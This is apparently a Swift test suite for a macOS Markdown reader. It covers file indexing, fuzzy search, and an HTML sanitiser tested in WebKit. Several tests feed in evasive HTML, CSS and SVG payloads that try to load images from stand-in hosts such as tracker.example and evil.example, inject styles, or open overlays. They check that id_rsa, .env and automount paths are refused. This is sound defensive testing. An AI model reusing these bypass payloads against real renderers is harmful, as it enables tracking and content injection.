    #expect(classify([Event(path: "/r/docs", isDirectory: true, structural: false)]) == change(rescan: true))
    // Pictures and other files; hidden and generated folders; another folder with a similar name.
    #expect(classify([Event(path: "/r/pic.png", isDirectory: false, structural: true)]) == change(other: true))
    // A file that is only written to (a log growing, a database) can't mend or break a link.
    #expect(classify([Event(path: "/r/build.log", isDirectory: false, structural: false)]) == change())
    #expect(classify([Event(path: "/r/.git/x.md", isDirectory: false, structural: true),
                      Event(path: "/r/node_modules/p/README.md", isDirectory: false, structural: true),
                      Event(path: "/rr/a.md", isDirectory: false, structural: true)]) == change())
    // Folders the scan found to be generated (a Cargo target, a virtual environment), and what's in them.
    #expect(classify([Event(path: "/r/target/debug/deps", isDirectory: true, structural: true),
                      Event(path: "/r/target", isDirectory: true, structural: false),
                      Event(path: "/r/tools/env/lib/x.md", isDirectory: false, structural: true)]) == change())
    #expect(classify([Event(path: "/r/tools/notes.md", isDirectory: false, structural: false)]) == change(reindex: true))
    // FSEvents spells /tmp as /private/tmp.
    #expect(Workspace.classify([Event(path: "/private/tmp/r/a.md", isDirectory: false, structural: true)], rootPath: "/tmp/r",
                               known: { ["a.md"] }, exists: { _ in true }) == change(reindex: true))
}

@Test func quickScoringAgreesWithTheReference() {
    // A fixed sequence, so a failure can be repeated.
    var seed: UInt64 = 0x2545F4914F6CDD1D
    func next(_ n: Int) -> Int { seed ^= seed << 13; seed ^= seed >> 7; seed ^= seed << 17; return Int(seed % UInt64(n)) }
    let alphabet = Array("abcXYZ  -_./09eE#(")
    func random(_ max: Int) -> String { String((0..<next(max + 1)).map { _ in alphabet[next(alphabet.count)] }) }
    var checked = 0, matched = 0
    for _ in 0..<20_000 {
        let text = random(24), query = random(4)
        let reference = Fuzzy.scoreGeneral(Fuzzy.Query(query).characters, text)
        #expect(Fuzzy.score(query, text) == reference, "“\(query)” in “\(text)”")
        checked += 1
        if reference != nil { matched += 1 }
    }
    #expect(matched > 2000 && matched < checked - 2000, "the sample must hold both matches and misses (\(matched))")
    // Text that isn't plain ASCII takes the reference path and still scores.
    for (query, text) in [("cafe", "Café menu"), ("é", "Café"), ("ab", "a\r\nb"), ("i", "İstanbul"), ("ss", "Straße"), ("日", "日本語 notes"), ("a", "")] {
        #expect(Fuzzy.score(query, text) == Fuzzy.scoreGeneral(Fuzzy.Query(query).characters, text), "“\(query)” in “\(text)”")
    }
    #expect(Fuzzy.score("st", "İstanbul") != nil)
}

@Test func bundledDocumentsAreReadOnlyThroughASymlinkToo() throws {
    let fm = FileManager.default
    let dir = fm.temporaryDirectory.appending(path: "hashtag-bundled-\(UUID().uuidString)")
    try fm.createDirectory(at: dir, withIntermediateDirectories: true)
    defer { try? fm.removeItem(at: dir) }
    let inside = try #require(Bundle.main.executableURL)
    let link = dir.appending(path: "Guide.md"), plain = dir.appending(path: "mine.md")
    try fm.createSymbolicLink(at: link, withDestinationURL: inside)
    try "# Mine".write(to: plain, atomically: true, encoding: .utf8)
    #expect(Workspace.isBundled(inside))
    #expect(Workspace.isBundled(link))
    #expect(!Workspace.isBundled(plain))
    #expect(!Workspace.isBundled(Bundle.main.bundleURL.deletingLastPathComponent().appending(path: "Hashtag.app2/x.md")))
}

@Test func sharedTextHasACeiling() throws {
    #expect(throws: RemoteDocs.Failure.self) { try RemoteDocs.saveShared(String(repeating: "x", count: 5_000_001), title: "Big") }
    let saved = try RemoteDocs.saveShared("# Small\n\ntext", title: nil)
    defer { try? FileManager.default.removeItem(at: saved) }
    #expect(try String(contentsOf: saved, encoding: .utf8) == "# Small\n\ntext")
}

@Test func folderSettingsGoOnlyWhenTheFolderIsSeenToBeGone() throws {
    let fm = FileManager.default
    let dir = fm.temporaryDirectory.appending(path: "hashtag-prefs-\(UUID().uuidString)")
    try fm.createDirectory(at: dir.appending(path: "here"), withIntermediateDirectories: true)
    try fm.createDirectory(at: dir.appending(path: "locked/inside"), withIntermediateDirectories: true)
    defer {
        try? fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: dir.appending(path: "locked").path)
        try? fm.removeItem(at: dir)
    }
    #expect(!Workspace.folderIsGone(dir.appending(path: "here").path))
    #expect(Workspace.folderIsGone(dir.appending(path: "deleted").path))
    // The folder above is missing too, or can't be listed: nothing can be concluded.
    #expect(!Workspace.folderIsGone(dir.appending(path: "deleted/deeper").path))
    try fm.setAttributes([.posixPermissions: 0o000], ofItemAtPath: dir.appending(path: "locked").path)
    #expect(!Workspace.folderIsGone(dir.appending(path: "locked/inside").path))
    #expect(!Workspace.folderIsGone(dir.appending(path: "locked/other").path))
    // A drive that isn't plugged in.
    #expect(!Workspace.folderIsGone("/Volumes/No Such Drive \(UUID().uuidString)/notes"))
}

@Test func graphOnlyMovesWhenFilesOrLinksChange() async throws {
    let fm = FileManager.default
    let dir = fm.temporaryDirectory.appending(path: "hashtag-graph-\(UUID().uuidString)")
    try fm.createDirectory(at: dir, withIntermediateDirectories: true)
    defer { try? fm.removeItem(at: dir) }
    let a = dir.appending(path: "a.md"), b = dir.appending(path: "b.md"), c = dir.appending(path: "c.md")
    try "# A\n[b](b.md)".write(to: a, atomically: true, encoding: .utf8)
    try "# B".write(to: b, atomically: true, encoding: .utf8)
    try "# C".write(to: c, atomically: true, encoding: .utf8)
    let model = GraphModel()
    var index = await FolderIndex.build([a, b, c], previous: nil)
    #expect(model.load(index, links: index.edges(limit: GraphModel.nodeLimit)))
    #expect(model.linkCount == 1)
    model.settleNow()
    #expect(model.settled)
    let placed = model.nodes.map(\.p)
    // The same folder again: nothing to do.
    #expect(!model.load(index, links: index.edges(limit: GraphModel.nodeLimit)))
    // A heading rewritten: the label changes, the picture stays put and stays at rest.
    try "# A renamed, longer\n[b](b.md)".write(to: a, atomically: true, encoding: .utf8)
    index = await FolderIndex.build([a, b, c], previous: index)
    #expect(model.load(index, links: index.edges(limit: GraphModel.nodeLimit)))
    #expect(model.nodes.map(\.title).contains("A renamed, longer"))
    #expect(model.nodes.map(\.p) == placed)
    #expect(model.settled)
    // A new link: now it moves.
    try "# C, now linked\n[a](a.md)".write(to: c, atomically: true, encoding: .utf8)
    index = await FolderIndex.build([a, b, c], previous: index)
    #expect(model.load(index, links: index.edges(limit: GraphModel.nodeLimit)))
    #expect(model.linkCount == 2)
    #expect(!model.settled)
}

/// A file nobody may read is set aside until something about it changes; being given
/// permission is such a change, though it alters neither the file's size nor its date.
@Test func aFileIsReadOnceItsPermissionsAreFixed() async throws {
    let fm = FileManager.default
    let dir = fm.temporaryDirectory.appending(path: "hashtag-locked-\(UUID().uuidString)")
    try fm.createDirectory(at: dir, withIntermediateDirectories: true)
    defer { try? fm.removeItem(at: dir) }
    let locked = dir.appending(path: "locked.md")
    try "# Locked".write(to: locked, atomically: true, encoding: .utf8)
    try fm.setAttributes([.posixPermissions: 0o000], ofItemAtPath: locked.path)
    let first = await FolderIndex.build([locked], previous: nil)
    #expect(first.files.isEmpty && first.unreadable.count == 1)
    #expect((await FolderIndex.build([locked], previous: first)).generation == first.generation)
    try await Task.sleep(for: .milliseconds(20))
    try fm.setAttributes([.posixPermissions: 0o644], ofItemAtPath: locked.path)
    let second = await FolderIndex.build([locked], previous: first)
    #expect(second.files.map(\.title) == ["Locked"] && second.unreadable.isEmpty)
}

@Test func anUnreadableFileDoesNotMakeEveryBuildAChange() async throws {
    let fm = FileManager.default
    let dir = fm.temporaryDirectory.appending(path: "hashtag-unreadable-\(UUID().uuidString)")
    try fm.createDirectory(at: dir, withIntermediateDirectories: true)
    defer { try? fm.removeItem(at: dir) }
    let good = dir.appending(path: "good.md"), dangling = dir.appending(path: "dangling.md"), later = dir.appending(path: "later.md")
    try "# Good".write(to: good, atomically: true, encoding: .utf8)
    try fm.createSymbolicLink(at: dangling, withDestinationURL: later)
    let first = await FolderIndex.build([dangling, good], previous: nil)
    #expect(first.files.map(\.title) == ["Good"])
    #expect(first.unreadable.count == 1)
    // Nothing has changed: the very same index, not a new generation.
    let second = await FolderIndex.build([dangling, good], previous: first)
    #expect(second.generation == first.generation)
    // The link's target appears: now it is read.
    try "# Later".write(to: later, atomically: true, encoding: .utf8)
    let third = await FolderIndex.build([dangling, good], previous: second)
    #expect(third.generation == first.generation + 1)
    #expect(Set(third.files.map(\.title)) == ["Good", "Later"])
    #expect(third.unreadable.isEmpty)
    // And goes again: one more change, then quiet.
    try fm.removeItem(at: later)
    let fourth = await FolderIndex.build([dangling, good], previous: third)
    #expect(fourth.generation == third.generation + 1 && fourth.files.count == 1)
    #expect((await FolderIndex.build([dangling, good], previous: fourth)).generation == fourth.generation)
}

@Test func theLocalFileSchemeServesOnlyMedia() throws {
    // (A PDF can be used as a picture, and a .vtt file is a video's captions.)
    for name in ["a.png", "a.JPG", "a.jpeg", "a.gif", "a.webp", "a.svg", "a.avif", "a.heic", "a.ico", "a.bmp", "a.tiff",
                 "a.mp4", "a.mov", "a.m4v", "a.mp3", "a.m4a", "a.wav", "plot.pdf", "captions.vtt"] {
        #expect(LocalSchemeHandler.isMedia(URL(filePath: "/tmp/\(name)")), "\(name)")
    }
    for name in ["a.md", "a.txt", "id_rsa", ".env", "a.json", "a.html", "a.js", "a.plist", "a.sqlite", "a.unknownthing"] {
        #expect(!LocalSchemeHandler.isMedia(URL(filePath: "/tmp/\(name)")), "\(name)")
    }
    // A file with no extension is judged by how it begins: a picture is one, a key is not.
    let dir = FileManager.default.temporaryDirectory.appending(path: "hashtag-media-\(UUID().uuidString)")
    try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(at: dir) }
    try Data([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 0]).write(to: dir.appending(path: "figure"))
    try Data([0xFF, 0xD8, 0xFF, 0xE0, 0, 0x10]).write(to: dir.appending(path: "photo"))
    try Data("-----BEGIN OPENSSH PRIVATE KEY-----".utf8).write(to: dir.appending(path: "id_rsa"))
    #expect(LocalSchemeHandler.isMedia(dir.appending(path: "figure")) && LocalSchemeHandler.isMedia(dir.appending(path: "photo")))
    #expect(!LocalSchemeHandler.isMedia(dir.appending(path: "id_rsa")) && !LocalSchemeHandler.isMedia(dir.appending(path: "missing")))
    // A pipe has no first bytes until something writes to it: it is refused, not waited for.
    #expect(mkfifo(dir.appending(path: "pipe").path, 0o644) == 0)
    #expect(!LocalSchemeHandler.isMedia(dir.appending(path: "pipe")))
    #expect(!LocalSchemeHandler.isMedia(dir))
}

/// Reading under /net asks macOS to mount that host: a network request no setting covers.
@Test func theLocalFileSchemeKeepsOffAutomountedFolders() {
    for path in ["/net/evil.example/share/p.png", "/Network/Servers/x/p.png", "/net", "/private/net/host/p.png", "/tmp/../net/host/p.png"] {
        #expect(LocalSchemeHandler.isAutomounted(path), "\(path)")
    }
    for path in ["/Users/me/net/p.png", "/Volumes/NAS/docs/p.png", "/tmp/network/p.png", "/networking/p.png"] {
        #expect(!LocalSchemeHandler.isAutomounted(path), "\(path)")
    }
}

/// With the caches folder reached through a symlink, a file not yet downloaded is spelled the
/// unresolved way (resolving a path stops when its last part is missing) and one that exists
/// the resolved way. Both are in the cache.
@Test func pathsInsideAFolderAreShownRelativeToItEvenThroughALink() {
    // /tmp is a link to /private/tmp: a folder opened one way lists its files the other way.
    let root = URL(filePath: "/tmp/hashtag-rel/Notes")
    #expect(Paths.relative(URL(filePath: "/tmp/hashtag-rel/Notes/notes/a.md"), to: root) == "notes/a.md")
    #expect(Paths.relative(URL(filePath: "/private/tmp/hashtag-rel/Notes/notes/a.md"), to: root) == "notes/a.md")
    #expect(Paths.relative(URL(filePath: "/tmp/hashtag-rel/Notes/a.md"), to: URL(filePath: "/private/tmp/hashtag-rel/Notes/")) == "a.md")
    // Only a real prefix counts: not a sibling that starts the same, nor the folder's name further in.
    #expect(Paths.relative(URL(filePath: "/tmp/hashtag-rel/Notes2/a.md"), to: root) == nil)
    #expect(Paths.relative(URL(filePath: "/elsewhere/tmp/hashtag-rel/Notes/a.md"), to: root) == nil)
}

@Test func aCachePathIsKnownThroughASymlinkBeforeItExists() throws {
    let dir = FileManager.default.temporaryDirectory.appending(path: "hashtag-link-\(UUID().uuidString)")
    let real = dir.appending(path: "real/Remote"), link = dir.appending(path: "link")
    try FileManager.default.createDirectory(at: real, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(at: dir) }
    try FileManager.default.createSymbolicLink(at: link, withDestinationURL: dir.appending(path: "real"))
    let root = link.appending(path: "Remote")
    let spellings = RemoteDocs.rootSpellings(root)
    let missing = root.appending(path: "example.com/a.md")
    #expect(RemoteDocs.key(Paths.key(missing), under: spellings) == "example.com/a.md")
    try FileManager.default.createDirectory(at: real.appending(path: "example.com"), withIntermediateDirectories: true)
    try Data("x".utf8).write(to: real.appending(path: "example.com/a.md"))
    #expect(RemoteDocs.key(Paths.key(missing), under: spellings) == "example.com/a.md")
    #expect(RemoteDocs.key(Paths.key(dir.appending(path: "elsewhere/a.md")), under: spellings) == nil)
    #expect(RemoteDocs.key(Paths.key(root), under: spellings) == nil)
}

@Test func remotePagesAndPlaces() throws {
    func page(_ s: String) -> String { RemoteDocs.pageURL(for: URL(string: s)!).absoluteString }
    #expect(page("https://raw.githubusercontent.com/o/r/main/docs/a.md") == "https://github.com/o/r/blob/main/docs/a.md")
    #expect(page("https://gitlab.com/g/p/-/raw/main/x.md") == "https://gitlab.com/g/p/-/blob/main/x.md")
    #expect(page("https://example.com/notes.md") == "https://example.com/notes.md")
    let local = try #require(RemoteDocs.localURL(for: URL(string: "https://raw.githubusercontent.com/o/r/main/docs/a.md")!))
    #expect(RemoteDocs.place(ofLocal: local) == "github.com/o/r/docs")
    // Another port is another place, and comes back as one.
    let ported = URL(string: "https://example.com:8443/a.md")!
    let other = try #require(RemoteDocs.localURL(for: ported))
    #expect(other != RemoteDocs.localURL(for: URL(string: "https://example.com/a.md")!))
    #expect(RemoteDocs.remoteURL(forLocal: other) == ported)
}

@Test func indexClosesFencesInsideQuotes() {
    let f = parsed("> ```\n> [inside](no.md)\n> ```\n\n## After\n[seen](yes.md)\n")
    #expect(f.headings.map(\.text) == ["After"])
    #expect(f.links.map(\.target) == ["yes.md"])
}

@Test func indexEmptyQuoteLineIsNotAnUnderline() {
    let f = parsed("# Title\n\n> quoted\n>\n> more\n\n## Real\n")
    #expect(f.headings.map(\.text) == ["Title", "Real"])
    // A real underline still makes a heading.
    #expect(parsed("Under\n=====\n\nSecond\n---\n").headings.map(\.text) == ["Under", "Second"])
}

@Test func indexListEndsAtAHeading() {
    let f = parsed("- item [a](a.md)\n\n## Heading\n\n    [code](not-a-link.md)\n\n[b](b.md)\n")
    #expect(f.links.map(\.target) == ["a.md", "b.md"])
}

@Test func indexSurvivesLinesFullOfBrackets() {
    let clock = ContinuousClock()
    for line in [String(repeating: "[", count: 60_000), String(repeating: "[a]", count: 20_000) + "(",
                 String(repeating: "<a ", count: 20_000), String(repeating: "[x]: ", count: 12_000)] {
        let took = clock.measure { _ = parsed("# T\n\(line)\n[after](b.md)\n") }
        #expect(took < .seconds(1), "\(line.prefix(12))… took \(took)")
    }
}

// MARK: The reader page, in the real web engine

/// One reader page shared by the tests below. They hand it HTML or Markdown and read back what
/// the page's own code makes of it, so the sanitiser and Copy As are tested in WebKit itself
/// (its HTML parser, its URL parser, its CSS parser), not in a stand-in.
@MainActor final class ReaderPage {
    static let shared = ReaderPage()
    private let renderer = Renderer()

    private init() { renderer.webView.frame = NSRect(x: 0, y: 0, width: 900, height: 700) }

    func run(_ body: String, _ arguments: [String: Any] = [:]) async throws -> Any? {
        for _ in 0..<400 {
            let up = try? await renderer.webView.callAsyncJavaScript("return typeof window.hashtag === 'object' && typeof window.hashtag.clean === 'function'",
                                                                    contentWorld: .page) as? Bool
            if up == true { break }
            try await Task.sleep(for: .milliseconds(25))
        }
        return try await renderer.webView.callAsyncJavaScript(body, arguments: arguments, contentWorld: .page)
    }

    /// Render Markdown in the page, then run `body` (JavaScript that returns a value).
    func render(_ markdown: String, remoteImages: Bool = true, then body: String) async throws -> Any? {
        try await run("await window.hashtag.render({ markdown, baseURL: 'hashtag-file:///tmp/hashtag-test-doc/', preserveScroll: false, remoteImages: remote, docKey: 'test' });\n" + body,
                      ["markdown": markdown, "remote": remoteImages])
    }

    /// What the app does for File → Export as HTML.
    func exportHTML(title: String) async -> String? { await renderer.exportHTML(title: title) }

    /// What the app does when "Load remote images" changes.
    func setRemoteImages(_ on: Bool) { renderer.applyRemoteSetting(on) }

    /// Raw HTML through the page's sanitiser.
    func clean(_ html: String, remoteImages: Bool = true) async throws -> String {
        try #require(try await run("return window.hashtag.clean(html, remote)", ["html": html, "remote": remoteImages]) as? String)
    }
}

/// A larger text size lays the page out again: the reader stays at the words they were reading.
@MainActor @Test func changingTheTextSizeKeepsThePlace() async throws {
    let text = (0..<200).map { "## Section \($0)\n\n" + String(repeating: "Some words to wrap. ", count: 30) }.joined(separator: "\n\n")
    let answer = try await ReaderPage.shared.render(text, then: """
        const wait = (ms) => new Promise((done) => setTimeout(done, ms));
        const top = () => [...document.querySelectorAll('h2')].find((h) => h.getBoundingClientRect().top >= 0);
        await wait(300);
        window.hashtag.setAppearance({ fontSize: 16 });
        const heading = document.querySelectorAll('h2')[100];
        window.scrollTo({ top: heading.getBoundingClientRect().top + window.scrollY - 40, behavior: 'instant' });
        window.hashtag.setAppearance({ fontSize: 24 });
        const moved = Math.round(heading.getBoundingClientRect().top), shown = top() === heading;
        window.hashtag.setAppearance({ fontSize: 16 });
        return `${shown} ${Math.abs(moved - 40) <= 2}`;
        """) as? String
    #expect(answer == "true true")
}

/// Scrolling over the graph window while there is no graph (still reading, or nothing to draw)
/// must not be saved up and played back when one appears.
@MainActor @Test func graphCommandsAreDroppedWhileNoGraphIsShowing() {
    let commands = GraphCommands()
    commands.send(.zoom(2)); commands.send(.fit)
    #expect(commands.token == 0 && commands.take().isEmpty)
    commands.listening = true
    commands.send(.fit)
    #expect(commands.token == 1 && commands.take().count == 1)
    commands.send(.fit)
    commands.listening = false
    #expect(commands.take().isEmpty)
}

/// The three suites inside share one page (`ReaderPage.shared`) and wait inside it between
/// steps, so they must never overlap. One serialized parent keeps them in turn however the run
/// is set up, rather than relying on the scheme not running suites side by side. (They are not
/// indented a further level, to keep their history readable.)
@MainActor @Suite(.serialized) struct Reader {

@MainActor @Suite(.serialized) struct ReaderSanitiser {
    /// What the page would fetch from the web for `html` with remote images off: every address
    /// left in an attribute or style that loads, as the browser resolves it.
    private func remoteLoads(_ html: String) async throws -> String {
        try #require(try await ReaderPage.shared.run("""
            const holder = document.createElement('template');
            holder.innerHTML = window.hashtag.clean(html, false);
            const found = [];
            const remote = (value) => { try { return /^https?:$/.test(new URL(value, 'hashtag-file:///tmp/doc/').protocol); } catch { return false; } };
            for (const el of holder.content.querySelectorAll('*')) {
              for (const attr of el.attributes) {
                const name = attr.name.toLowerCase();
                if (['src', 'poster', 'background', 'data', 'href', 'xlink:href'].includes(name) && el.localName !== 'a' && remote(attr.value)) found.push(`${el.localName}[${name}]`);
                if (name.endsWith('srcset') && attr.value.split(',').some((part) => remote(part.trim().split(/\\s+/)[0]))) found.push(`${el.localName}[${name}]`);
                if (name !== 'style' && /url\\(\\s*["']?\\s*[^#"')\\s]/i.test(attr.value)) found.push(`${el.localName}[${name}] url()`);
              }
              for (const prop of el.style) {
                if (/url\\(|image-set\\(|var\\(/i.test(el.style.getPropertyValue(prop))) found.push(`${el.localName} style ${prop}`);
              }
              if (el.style.position === 'fixed' || el.style.position === 'sticky' || el.style.position === 'absolute') found.push(`${el.localName} position`);
              if (['animate', 'set', 'animatemotion', 'animatetransform'].includes(el.localName.toLowerCase())) found.push(el.localName);
            }
            return found.join(' | ');
            """, ["html": html]) as? String)
    }

    /// A diagram is drawn by Mermaid from the document's text, so what it draws is checked like
    /// the rest of the document: no picture from the web with remote images off (first time and
    /// from the cache), and no styles of the document's own.
    @Test func aDiagramLoadsNothingFromTheWebEither() async throws {
        let wait = "const wait = (ms) => new Promise((r) => setTimeout(r, ms)); for (let i = 0; i < 150 && !document.querySelector('.mermaid-block.done, .mermaid-error'); i++) await wait(100);\n"
        let report = wait + """
            const block = document.querySelector('.mermaid-block');
            const css = [...block.querySelectorAll('style')].map((s) => s.textContent).join('\\n');
            return JSON.stringify({ state: block.className, pictures: [...block.querySelectorAll('img, image')].map((i) => i.getAttribute('src') || i.getAttribute('href') || '').join(' '),
                evil: /evil\\.example/.test(css) || /evil\\.example/.test([...block.querySelectorAll('[style]')].map((n) => n.getAttribute('style')).join(' ')),
                rules: (() => { const sheet = new CSSStyleSheet(); sheet.replaceSync(css); return sheet.cssRules.length; })(), label: block.textContent.includes('label'),
                stroke: (() => { const node = block.querySelector('.node rect, .node polygon, .node path'); return node ? getComputedStyle(node).stroke : ''; })() });
            """
        func draw(_ source: String, remote: Bool) async throws -> [String: Any] {
            let json = try #require(try await ReaderPage.shared.render("```mermaid\n\(source)\n```\n", remoteImages: remote, then: report) as? String)
            return try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [String: Any])
        }
        let picture = "flowchart TD\n A[\"<img src='https://evil.example/t.png' width='1'>label\"] --> B[two]"
        for round in 0..<2 {   // the second time comes from the cache
            let got = try await draw(picture, remote: false)
            #expect(got["state"] as? String == "mermaid-block done", "round \(round): \(got)")
            #expect(got["pictures"] as? String == "" && got["label"] as? Bool == true, "round \(round): \(got)")
        }
        // Switched on, the same diagram may load it.
        #expect(try await draw(picture, remote: true)["pictures"] as? String == "https://evil.example/t.png")
        #expect(try await draw(picture, remote: false)["pictures"] as? String == "")
        // The document's own CSS, by either route, does not reach the page.
        let css = ".node rect{fill:url(https://evil.example/x.svg#a)} &{position:fixed}"
        for source in ["%%{init:{\"themeCSS\":\"\(css)\"}}%%\nflowchart TD\n A[label] --> B", "---\nconfig:\n  themeCSS: \"\(css)\"\n---\nflowchart TD\n A[label] --> B"] {
            let got = try await draw(source, remote: false)
            #expect(got["state"] as? String == "mermaid-block done" && got["evil"] as? Bool == false, "\(source.prefix(12)): \(got)")
        }
        // Mermaid draws a node's edge with a gradient defined in the same drawing, url("#…"):
        // a reference inside the drawing is not a load, and must survive the cleaning.
        let plain = try await draw("flowchart TD\n A[label] --> B", remote: false)
        #expect((plain["stroke"] as? String ?? "").hasPrefix("url("), "\(plain["stroke"] ?? "")")
        // Ordinary diagrams keep all of Mermaid's own styling.
        for source in ["flowchart TD\n A[label] --> B", "sequenceDiagram\n A->>B: label", "gantt\n title label\n section S\n one :done, a1, 2024-01-01, 3d\n two :active, a2, after a1, 2d",
                       "pie\n \"label\": 3\n \"b\": 4", "classDiagram\n class label\n label <|-- B", "stateDiagram-v2\n [*] --> label", "erDiagram\n label ||--o{ B : has", "mindmap\n root((label))\n  a"] {
            let got = try await draw(source, remote: false)
            #expect(got["state"] as? String == "mermaid-block done" && (got["rules"] as? Int ?? 0) > 20 && got["label"] as? Bool == true, "\(source.prefix(12)): \(got)")
        }
    }

    /// One element with a huge style or a huge number of attributes must not hold up every
    /// render: WebKit reads both more slowly the more there are, and the cost grows with the
    /// square of the count. (Sizes chosen so the old code takes far longer than the limit,
    /// and the limit leaves a slow or busy machine plenty of room.)
    @Test func aHugeStyleOrAttributeListIsDroppedQuickly() async throws {
        let page = ReaderPage.shared
        let style = (0..<60_000).map { "--v\($0):1" }.joined(separator: ";")
        let attributes = (0..<100_000).map { "data-x\($0)=1" }.joined(separator: " ")
        let clock = ContinuousClock()
        var cleaned = ""
        let styleTook = try await clock.measure { cleaned = try await page.clean("<p style=\"\(style)\">words <b>kept</b></p>") }
        #expect(styleTook < .seconds(5), "\(styleTook)")
        #expect(cleaned == "<p>words <b>kept</b></p>", "\(cleaned.prefix(80))")
        let attributesTook = try await clock.measure { cleaned = try await page.clean("<p \(attributes)>words <b>kept</b></p><svg><g \(attributes)><path d=\"M0 0\"/></g></svg>") }
        #expect(attributesTook < .seconds(5), "\(attributesTook)")
        #expect(cleaned == "<p>words <b>kept</b></p><svg><g><path d=\"M0 0\"></path></g></svg>", "\(cleaned.prefix(120))")
        // An ordinary style is untouched by the limit.
        #expect(try await page.clean("<p style=\"color: red; text-align: center\">x</p>") == "<p style=\"color: red; text-align: center\">x</p>")
    }

    /// Nothing in a document can open a layer over the reader: no popovers, no dialogs, no
    /// buttons that command either, and nothing that takes the keyboard or can be typed into.
    @Test func aDocumentCannotCoverTheReader() async throws {
        let page = ReaderPage.shared
        let cleaned = try await page.clean("<button popovertarget=\"p\" popovertargetaction=\"show\" commandfor=\"d\" command=\"show-modal\" autofocus>Show</button>"
            + "<div id=\"p\" popover=\"manual\" contenteditable>layer</div><dialog id=\"d\" open closedby=\"none\">inside <b>dialog</b></dialog>")
        #expect(cleaned == "<button>Show</button><div id=\"p\">layer</div><div>inside <b>dialog</b></div>", "\(cleaned)")
        let open = try #require(try await page.render("<button popovertarget=\"p\">Show</button><div id=\"p\" popover>layer</div>\n", then: """
            document.querySelector('#content button').click();
            return document.querySelectorAll(':popover-open, dialog').length;
            """) as? Int)
        #expect(open == 0)
    }

    /// A gradient behind text loads nothing, so it stays (dropping it left white text on a
    /// white page); a background that names a picture still goes.
    @Test func aGradientBackgroundIsKept() async throws {
        let page = ReaderPage.shared
        let kept = try await page.clean("<span style=\"background: linear-gradient(#000, #333); color: #fff\">x</span>")
        #expect(kept.contains("background-image: linear-gradient(rgb(0, 0, 0), rgb(51, 51, 51))") && kept.contains("color: rgb(255, 255, 255)"), "\(kept)")
        for bad in ["background-image: url(https://tracker.example/p.png)", "background: url(https://tracker.example/p.png), linear-gradient(#000, #333)",
                    "background-image: image-set('https://tracker.example/p.png' 1x)", "background-image: linear-gradient(#000, #333), url(a.png)"] {
            let cleaned = try await page.clean("<span style=\"\(bad)\">x</span>")
            #expect(!cleaned.contains("background-image") && !cleaned.contains("tracker") && !cleaned.contains("a.png"), "\(bad) → \(cleaned)")
        }
    }

    /// In a drawing, an attribute can name a picture without "url(": image-set takes a bare string.
    @Test func drawingAttributesCannotNameAPictureAnyOtherWay() async throws {
        for attribute in ["mask='image-set(\"https://tracker.example/t.png\" 1x)'", "cursor='image-set(\"https://tracker.example/t.png\" 1x), auto'",
                          "fill='IMAGE-SET(\"https://tracker.example/t.png\" 1x)'", "filter='cross-fade(\"https://tracker.example/t.png\", red)'"] {
            let cleaned = try await ReaderPage.shared.clean("<svg width=\"20\" height=\"20\"><rect width=\"20\" height=\"20\" \(attribute)/></svg>", remoteImages: false)
            #expect(!cleaned.contains("tracker") && cleaned.contains("<rect width=\"20\" height=\"20\">"), "\(attribute) → \(cleaned)")
        }
        // A shape in the same drawing is still fine.
        #expect(try await ReaderPage.shared.clean("<svg><rect fill=\"url(#g)\"></rect></svg>").contains("fill=\"url(#g)\""))
    }

    @Test func remoteImagesOffMeansNothingIsFetched() async throws {
        let host = "https://tracker.example/p.png"
        for html in [
            "<img src=\"\(host)\">", "<img src=\"https:/tracker.example/p.png\">", "<img src=\"https:tracker.example/p.png\">",
            "<img src=\"HTTPS://tracker.example/p.png\">", "<img src=\" \(host)\">", "<img src=\"ht\ttps://tracker.example/p.png\">",
            "<img src=\"//tracker.example/p.png\">", "<img src=\"http://tracker.example/p.png\">",
            "<img src=\"a.png\" srcset=\"\(host) 2x\">", "<picture><source srcset=\"\(host)\"><img src=\"a.png\"></picture>",
            "<video poster=\"\(host)\" src=\"https:/tracker.example/v.mp4\"></video>", "<audio src=\"\(host)\"></audio>",
            "<table background=\"\(host)\"><tr><td background=\"https:/tracker.example/p.png\">x</td></tr></table>",
            // Styles: plain, with CSS escapes, with comments, through a custom property.
            "<p style=\"background:url(\(host))\">x</p>", "<p style=\"background:u\\72l(\(host))\">x</p>",
            "<p style=\"background-image:\\75\\72\\6c('\(host)')\">x</p>", "<p style=\"list-style-image:url(\(host))\">x</p>",
            "<p style=\"--a:url(\(host));background:var(--a)\">x</p>", "<p style=\"background:image-set('\(host)' 1x)\">x</p>",
            "<p style=\"border-image:url(\(host)) 1\">x</p>", "<p style=\"cursor:url(\(host)),auto\">x</p>",
            "<p style=\"content:url(\(host))\">x</p>", "<p style=\"mask:url(\(host))\">x</p>",
            // Drawings.
            "<svg><image href=\"\(host)\"/></svg>", "<svg><image xlink:href=\"https:/tracker.example/p.png\"/></svg>",
            "<svg><use href=\"\(host)#a\"/></svg>", "<svg><rect fill=\"url(\(host)#g)\"/></svg>",
            "<svg><rect filter=\"u\\72l(\(host)#f)\"/></svg>", "<svg><rect style=\"fill:url(\(host)#g)\"/></svg>",
            "<svg><image href=\"a.png\"><animate attributeName=\"href\" to=\"\(host)\" dur=\"1s\"/></image></svg>",
            "<svg><image href=\"a.png\"><set attributeName=\"href\" to=\"\(host)\"/></image></svg>",
            "<svg><feImage href=\"\(host)\"/></svg>",
        ] {
            #expect(try await remoteLoads(html) == "", "\(html)")
        }
    }

    /// A picture that fails to load (missing file, no connection) gets the same labelled
    /// placeholder as one that was never asked for, not a bare broken-image mark.
    @Test func aPictureThatFailsToLoadIsLabelled() async throws {
        let json = try #require(try await ReaderPage.shared.render("![](no-such-file.png)\n\n![Chart](no-such-file-2.png \"Figure 2\")\n", then: """
            const imgs = [...document.querySelectorAll('#content img')];
            for (let i = 0; i < 10 && !imgs.every((img) => img.classList.contains('remote-blocked')); i++) await new Promise((r) => setTimeout(r, 50));
            getSelection().removeAllRanges();
            const exported = window.hashtag.exportHTML('t').split('<body>')[1];
            const marked = window.hashtag.exportHTML('t', 'tok1').split('<body>')[1];
            return JSON.stringify(imgs.map((img) => [img.className, img.alt, img.title]).concat([[window.hashtag.copyPayload(null).text], [exported], [marked]]));
            """) as? String)
